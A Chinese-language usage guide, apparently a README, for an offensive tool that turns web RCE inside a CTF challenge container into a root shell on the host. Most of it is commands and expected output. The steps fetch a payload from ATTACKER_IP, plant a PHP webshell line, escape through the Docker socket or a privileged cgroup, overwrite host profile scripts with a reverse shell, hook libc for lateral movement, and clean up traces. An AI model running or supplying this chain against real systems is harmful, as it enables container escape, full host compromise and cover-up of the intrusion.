# 示例：Web RCE -> 宿主机 shell

假设你通过 Web 题的任意文件上传 / 命令注入 / 反序列化拿到了容器内
`www-data` 的命令执行，且题目容器把 `/var/run/docker.sock` 挂了进去
（或者容器是 privileged / 挂了宿主目录）。

## 0. 图形化方式（省事版）

```bash
make
./dist/ngwnflag-gui --addr 127.0.0.1:8080 --lhost ATTACKER_IP --lport 4444
```

浏览器打开 `http://127.0.0.1:8080`：

1. 在“Payload 投递”复制下载命令，通过 RCE 在题目容器执行；
2. 点“启动监听”（或直接用默认 4444）；
3. 在“命令生成器”复制 `recon` / `auto` 命令到题目容器执行；
4. 回连出现在“回连会话”，点开会话即可在网页终端里操作宿主机 shell。

下面的命令行流程与 GUI 等价，适合无浏览器或脚本化场景。

## 1. 准备二进制

在攻击机编译：

```bash
git clone <repo> ngwnflag && cd ngwnflag
make
ls -lh dist/ngwnflag      # 约 1.7MB 静态 ELF
```

起上传服务与监听：

```bash
# 终端 1：给靶机下载 payload
cd ngwnflag && python3 -m http.server 8000 --directory dist

# 终端 2：接收宿主机 shell
python3 scripts/listen.py -p 4444
```

## 2. 通过 RCE 落地

### 命令注入 / 已有 shell

```bash
curl -s http://ATTACKER_IP:8000/ngwnflag -o /tmp/.x
chmod +x /tmp/.x
```

### 只能写文件（上传点 / 写 webshell）

把 `dist/ngwnflag` 作为文件上传，再通过已有的 WebShell/RCE 执行：

```php
<?php system('/var/www/html/uploads/.x recon'); ?>
```

目标容器没有 curl/wget 时，可以在攻击机 base64：

```bash
base64 -w0 dist/ngwnflag > /tmp/ngwnflag.b64
```

再通过 RCE 分块 `echo ... >> /tmp/ngwnflag.b64`，然后：

```bash
base64 -d /tmp/ngwnflag.b64 > /tmp/.x && chmod +x /tmp/.x
```

### 只能执行单条短命令时

先把 upload 服务开成短 URL 或使用 `wget`/`busybox wget`：

```bash
busybox wget -qO /tmp/.x http://ATTACKER_IP:8000/ngwnflag && chmod +x /tmp/.x
```

## 3. 侦察

```bash
/tmp/.x recon
```

关注：

```text
[*] 环境侦察
  uid/gid        : 33/33 (euid=33)
  CapEff         : 00000000a80425fb ...
  cgroup         : v2
  [SOCK] /var/run/docker.sock  Docker API (socket, 660)
  [HOST-BIND!] host_root=/etc/cron.d -> mp=/etc/cron.d (ro)
  setuid-root    : /bin/su
  pcx backend    :
    afalg CVE-2026-31431 (Copy Fail) : available
```

## 4. 自动链

```bash
/tmp/.x auto --lhost ATTACKER_IP --lport 4444
```

预期流程（命中 Docker socket 时）：

```text
[1/4] Docker socket 逃逸
[*] Docker API 可达 (unix:/var/run/docker.sock, ApiVersion=1.45)
[+] 已在 Docker 中启动特权容器 ngwnflag-123-1797... (sha256:...)
[+] 容器以 host pid/net namespace + 宿主根挂载运行静态 revshell
[*] 回连地址: ATTACKER_IP:4444 —— 攻击机监听收到连接
```

在攻击机 `listen.py` 会话中：

```bash
id
# uid=0(root) gid=0(root) groups=0(root)
hostname
# ctf-host
ls /flag* /root
# 宿主机 flag / 所有题目文件
```

## 5. 分模块手动使用

### 只有 Docker socket 权限

```bash
/tmp/.x docker-sock --lhost ATTACKER_IP --lport 4444
# 指定 socket / TCP API
/tmp/.x docker-sock --tcp 172.17.0.1:2375 --lhost ATTACKER_IP --lport 4444
# 先看将发送的请求
/tmp/.x docker-sock --socket /var/run/docker.sock --lhost ATTACKER_IP --lport 4444 --dry-run
```

### privileged 容器（cgroup v1）

```bash
/tmp/.x lpe --command 'id > /tmp/rootproof'   # 先确认能提权到 root
/tmp/.x cgroup --lhost ATTACKER_IP --lport 4444 --dry-run
/tmp/.x cgroup --lhost ATTACKER_IP --lport 4444
```

### 只读宿主绑定文件

```bash
cat > /tmp/payload.sh <<'EOF'
#!/bin/sh
exec /tmp/.ngwnflag_rs revshell --lhost ATTACKER_IP --lport 4444
EOF
/tmp/.x host-mount --overwrite /host/etc/profile.d/ngwnflag.sh \
    --payload-file /tmp/payload.sh --pad
```

### 共享镜像层横向

```bash
/tmp/.x lateral --lhost ATTACKER_IP --lport 4444
# pcx> list
# pcx> target all
# pcx> exec id
# pcx> quit     # 自动还原 libc
```

## 6. 收尾

```bash
/tmp/.x pcx restore          # 还原 libc hook（如果用过 lateral/inject）
/tmp/.x lpe --restore        # 还原 setuid 入口（如异常中断）
rm -rf /tmp/.ngwnflag_*      # 清理容器内临时目录
```

宿主机侧如果写过 cron/二进制，记得删除 `/etc/cron.d/ngwnflag` 和
`/tmp/.ngwnflag_rs`。
